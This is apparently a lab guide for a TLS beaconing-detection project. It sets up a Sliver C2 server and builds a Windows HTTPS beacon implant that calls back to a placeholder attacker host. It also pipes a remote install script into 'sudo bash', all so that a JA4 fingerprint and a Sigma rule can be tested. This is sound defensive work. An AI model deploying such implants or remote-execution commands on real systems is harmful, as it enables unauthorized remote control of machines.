# Sliver HTTPS implant — lab profile

[Sliver](https://github.com/BishopFox/sliver) is the C2 for the encrypted-C2
detection story. It exercises the TLS Forensics Engine end-to-end and gives
you a real JA4 to fingerprint.

## Server (ATT01 / Kali)
```bash
# install
curl https://sliver.sh/install | sudo bash
sliver

# inside the sliver console — HTTPS listener with a self-signed cert
https --lport 443
# generate a beaconing implant with jitter (long-poll C2 signature)
generate beacon --http ATT01_IP --seconds 30 --jitter 10 --os windows --arch amd64 --save /tmp/
```

## Victim (WS01)
Transfer and run the generated implant (simulating post-exploitation). It
will beacon to ATT01:443 every ~30s ±10s over HTTPS.

## Record the JA4 (this is the deliverable)
On SENSOR01, read the JA4 the Zeek+JA4 plugin logged for the implant's flows:
```bash
cat zeek_logs/ssl.log | zeek-cut server_name ja4 | grep <ATT01_IP or beacon SNI>
```
Paste that JA4 into `detections/sigma/command_and_control/sliver_https_ja4.yml`
(replace the placeholder) and re-run `make convert`.

## Then confirm the engine fires
Point the engine at the sensor's `ssl.log`/`conn.log`, let it score the
window, and confirm a `BEACON` verdict lands in `forensics.db`. Run the
bridge to push it into Elastic:
```bash
python ../../bridge/ptls_to_ecs.py --db /path/to/forensics.db \
    --elasticsearch https://SIEM01:9200 --index ptls-alerts --no-verify-tls
```

## Safety
Lab-only, on an isolated network. Do not run C2 implants on any machine or
network you are not authorized to test.
